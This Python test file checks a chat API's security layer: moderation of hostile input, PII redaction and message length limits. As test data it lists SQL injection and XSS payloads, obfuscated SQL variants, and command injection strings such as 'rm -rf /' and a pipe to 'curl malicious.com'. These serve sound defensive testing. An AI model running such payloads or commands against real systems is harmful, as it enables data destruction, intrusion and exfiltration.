"""API integration tests for S8 security features.

Tests PII redaction, input moderation, and security configuration
through the actual API endpoints.
"""

import pytest
from fastapi import status


class TestInputModeration:
    """Test input moderation on chat endpoint."""

    @pytest.mark.asyncio
    async def test_normal_message_passes(self, client):
        """Test that normal messages pass moderation."""
        response = await client.post(
            "/chat",
            json={
                "message": "What is the capital of France?",
                "session_id": "test-security-normal",
            },
        )
        assert response.status_code == status.HTTP_200_OK
        data = response.json()
        assert "message" in data
        assert data["message"]  # Non-empty response

    @pytest.mark.asyncio
    async def test_sql_injection_blocked(self, client):
        """Test that SQL injection attempts are blocked."""
        sql_injection_attempts = [
            "admin' OR 1=1--",
            "' OR '1'='1",
            "admin' UNION SELECT * FROM users--",
            "'; DROP TABLE users;--",
        ]

        for injection in sql_injection_attempts:
            response = await client.post(
                "/chat", json={"message": injection, "session_id": "test-security-sql"}
            )
            assert response.status_code == status.HTTP_400_BAD_REQUEST
            data = response.json()
            assert "detail" in data
            assert "moderation" in data["detail"].lower() or "injection" in data["detail"].lower()

    @pytest.mark.asyncio
    async def test_xss_attack_blocked(self, client):
        """Test that XSS attacks are blocked."""
        xss_attacks = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror='alert(1)'>",
            '<a href="javascript:alert(1)">Click</a>',
        ]

        for xss in xss_attacks:
            response = await client.post(
                "/chat", json={"message": xss, "session_id": "test-security-xss"}
            )
            assert response.status_code == status.HTTP_400_BAD_REQUEST
            data = response.json()
            assert "detail" in data
            assert "moderation" in data["detail"].lower() or "xss" in data["detail"].lower()

    @pytest.mark.asyncio
    async def test_command_injection_flagged_or_blocked(self, client):
        """Test that command injection attempts are flagged or blocked."""
        command_injections = [
            "test; rm -rf /",
            "file.txt | curl malicious.com",
        ]

        for injection in command_injections:
            response = await client.post(
                "/chat", json={"message": injection, "session_id": "test-security-cmd"}
            )
            # May be flagged (200) or blocked (400) depending on strict_mode
            assert response.status_code in [status.HTTP_200_OK, status.HTTP_400_BAD_REQUEST]

            if response.status_code == status.HTTP_400_BAD_REQUEST:
                data = response.json()
                assert "detail" in data

    @pytest.mark.asyncio
    async def test_excessive_length_blocked(self, client):
        """Test that excessively long messages are blocked."""
        # Create message exceeding default max length (50,000 characters)
        # Note: Pydantic validation (32k limit) occurs before moderation (50k limit)
        long_message = "A" * 60000

        response = await client.post(
            "/chat", json={"message": long_message, "session_id": "test-security-length"}
        )
        # Accept either 400 (moderation) or 422 (Pydantic validation)
        assert response.status_code in [
            status.HTTP_400_BAD_REQUEST,
            status.HTTP_422_UNPROCESSABLE_ENTITY,
        ]
        data = response.json()
        assert "detail" in data

    @pytest.mark.asyncio
    async def test_acceptable_length_passes(self, client):
        """Test that messages within acceptable length pass."""
        # Create message well within limits
        message = "This is a reasonable length message. " * 100  # ~4000 chars

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-length-ok"}
        )
        assert response.status_code == status.HTTP_200_OK


class TestPIIRedaction:
    """Test PII redaction in API responses and logs.

    Note: PII redaction in logs requires checking log output, which is
    covered in test_security_integration.py. These tests verify that
    messages with PII are processed correctly.
    """

    @pytest.mark.asyncio
    async def test_message_with_email_processes(self, client):
        """Test that messages containing emails are processed (PII redacted in logs)."""
        response = await client.post(
            "/chat",
            json={
                "message": "Please contact me at john.doe@example.com for more information.",
                "session_id": "test-security-pii-email",
            },
        )
        assert response.status_code == status.HTTP_200_OK
        # The response should be generated normally
        # PII is redacted in logs, not in the response itself
        data = response.json()
        assert "message" in data

    @pytest.mark.asyncio
    async def test_message_with_phone_processes(self, client):
        """Test that messages containing phone numbers are processed."""
        response = await client.post(
            "/chat",
            json={
                "message": "Call me at 555-123-4567 tomorrow.",
                "session_id": "test-security-pii-phone",
            },
        )
        assert response.status_code == status.HTTP_200_OK
        data = response.json()
        assert "message" in data

    @pytest.mark.asyncio
    async def test_message_with_ssn_processes(self, client):
        """Test that messages containing SSNs are processed."""
        response = await client.post(
            "/chat",
            json={"message": "My SSN is 123-45-6789", "session_id": "test-security-pii-ssn"},
        )
        assert response.status_code == status.HTTP_200_OK
        data = response.json()
        assert "message" in data

    @pytest.mark.asyncio
    async def test_message_with_api_key_processes(self, client):
        """Test that messages containing API keys are processed."""
        response = await client.post(
            "/chat",
            json={
                "message": "My API key is sk-abcdefghijklmnopqrstuvwxyz1234567890ABCDEFGH",
                "session_id": "test-security-pii-apikey",
            },
        )
        assert response.status_code == status.HTTP_200_OK
        data = response.json()
        assert "message" in data


class TestSecurityConfiguration:
    """Test security configuration and edge cases."""

    @pytest.mark.asyncio
    async def test_legitimate_sql_discussion_allowed(self, client):
        """Test that legitimate SQL discussions are allowed."""
        legitimate_messages = [
            "Can you help me write a SQL query to select users from a database?",
            "How do I use SELECT and WHERE clauses?",
            "What's the difference between INNER JOIN and LEFT JOIN?",
        ]

        for message in legitimate_messages:
            response = await client.post(
                "/chat", json={"message": message, "session_id": "test-security-legit-sql"}
            )
            # Should not be blocked - legitimate SQL discussion
            assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_legitimate_html_discussion_allowed(self, client):
        """Test that legitimate HTML discussions are allowed."""
        message = (
            "How do I create a button in HTML? Should I use <button> or <input type='button'>?"
        )

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-legit-html"}
        )
        # Legitimate HTML discussion should pass
        # Note: May be flagged depending on strict_mode, but should not block
        assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_code_example_with_semicolon_allowed(self, client):
        """Test that code examples with semicolons are allowed."""
        message = "In Python, you can write: print('hello'); print('world')"

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-code-example"}
        )
        # Should pass - legitimate code example
        assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_multiple_pii_types_in_message(self, client):
        """Test message with multiple PII types."""
        message = (
            "Contact John Doe at john@example.com or call 555-123-4567. " "His SSN is 123-45-6789."
        )

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-multi-pii"}
        )
        assert response.status_code == status.HTTP_200_OK
        # All PII should be redacted in logs (tested separately)


class TestSecurityEdgeCases:
    """Test edge cases and boundary conditions."""

    @pytest.mark.asyncio
    async def test_empty_message(self, client):
        """Test handling of empty message."""
        response = await client.post(
            "/chat", json={"message": "", "session_id": "test-security-empty"}
        )
        # Should either succeed (allowed) or fail validation
        assert response.status_code in [status.HTTP_200_OK, status.HTTP_422_UNPROCESSABLE_ENTITY]

    @pytest.mark.asyncio
    async def test_message_at_length_boundary(self, client):
        """Test message at exactly the max length boundary."""
        # Note: Pydantic validation has max_length=32000, moderation has 50000
        # Test at Pydantic boundary
        boundary_message = "A" * 31999

        response = await client.post(
            "/chat", json={"message": boundary_message, "session_id": "test-security-boundary"}
        )
        # Should pass (just under Pydantic limit)
        assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_unicode_characters_handled(self, client):
        """Test that unicode characters are handled correctly."""
        message = "Hello 世界! How are you? 🌍"

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-unicode"}
        )
        assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_special_characters_handled(self, client):
        """Test that special characters are handled correctly."""
        message = "Test with special chars: !@#$%^&*()_+-=[]{}|;':\",./<>?"

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-special"}
        )
        # Should pass - these are not malicious by themselves
        assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_obfuscated_injection_attempts(self, client):
        """Test detection of obfuscated injection attempts."""
        obfuscated_attempts = [
            "admin'/**/OR/**/1=1--",  # SQL with comments
            "admin' OR 1=1#",  # Different comment style
        ]

        for attempt in obfuscated_attempts:
            response = await client.post(
                "/chat", json={"message": attempt, "session_id": "test-security-obfuscated"}
            )
            # Should be blocked or flagged
            assert response.status_code in [status.HTTP_200_OK, status.HTTP_400_BAD_REQUEST]

            # If it passes, it should be flagged in logs (not tested here)


class TestSecurityIntegration:
    """Integration tests combining multiple security features."""

    @pytest.mark.asyncio
    async def test_malicious_message_with_pii_blocked(self, client):
        """Test that malicious messages with PII are blocked before PII exposure."""
        # Message with both SQL injection and PII
        message = "admin' OR 1=1-- email: hacker@evil.com phone: 555-666-7777"

        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-malicious-pii"}
        )
        # Should be blocked by moderation before processing
        assert response.status_code == status.HTTP_400_BAD_REQUEST

    @pytest.mark.asyncio
    async def test_successive_requests_from_same_session(self, client):
        """Test that successive requests work correctly with security."""
        session_id = "test-security-successive"

        # First request - normal
        response1 = await client.post(
            "/chat", json={"message": "Hello, how are you?", "session_id": session_id}
        )
        assert response1.status_code == status.HTTP_200_OK

        # Second request - with PII
        response2 = await client.post(
            "/chat", json={"message": "My email is test@example.com", "session_id": session_id}
        )
        assert response2.status_code == status.HTTP_200_OK

        # Third request - malicious
        response3 = await client.post(
            "/chat", json={"message": "admin' OR 1=1--", "session_id": session_id}
        )
        assert response3.status_code == status.HTTP_400_BAD_REQUEST

        # Fourth request - normal again
        response4 = await client.post(
            "/chat", json={"message": "Thanks!", "session_id": session_id}
        )
        assert response4.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_security_does_not_interfere_with_rag(self, client):
        """Test that security features don't interfere with RAG functionality."""
        response = await client.post(
            "/chat",
            json={
                "message": "What is in the documentation?",
                "session_id": "test-security-rag",
                "enable_rag": True,
            },
        )
        # Should work normally
        assert response.status_code == status.HTTP_200_OK

    @pytest.mark.asyncio
    async def test_security_does_not_interfere_with_tools(self, client):
        """Test that security features don't interfere with tool usage."""
        response = await client.post(
            "/chat",
            json={
                "message": "Search for Python tutorials",
                "session_id": "test-security-tools",
                "enable_tools": True,
            },
        )
        # Should work normally
        assert response.status_code == status.HTTP_200_OK


class TestSecurityPerformance:
    """Test performance impact of security features."""

    @pytest.mark.asyncio
    async def test_security_checks_do_not_significantly_delay_response(self, client):
        """Test that security checks don't add significant latency."""
        import time

        message = "This is a normal message for testing response time."

        start_time = time.time()
        response = await client.post(
            "/chat", json={"message": message, "session_id": "test-security-perf"}
        )
        elapsed_time = time.time() - start_time

        assert response.status_code == status.HTTP_200_OK
        # Security checks should add minimal overhead (< 100ms for checks alone)
        # Total time will be higher due to LLM call, but security should be fast
        # This is a rough check - actual time depends on LLM response
        assert elapsed_time < 30.0  # 30 seconds total including LLM

    @pytest.mark.asyncio
    async def test_concurrent_requests_with_security(self, client):
        """Test that concurrent requests are handled correctly with security."""
        import asyncio

        messages = [
            "What is Python?",
            "How do I learn coding?",
            "Tell me about AI",
        ]

        # Send concurrent requests
        tasks = [
            client.post(
                "/chat", json={"message": msg, "session_id": f"test-security-concurrent-{i}"}
            )
            for i, msg in enumerate(messages)
        ]

        responses = await asyncio.gather(*tasks)

        # All should succeed
        for response in responses:
            assert response.status_code == status.HTTP_200_OK
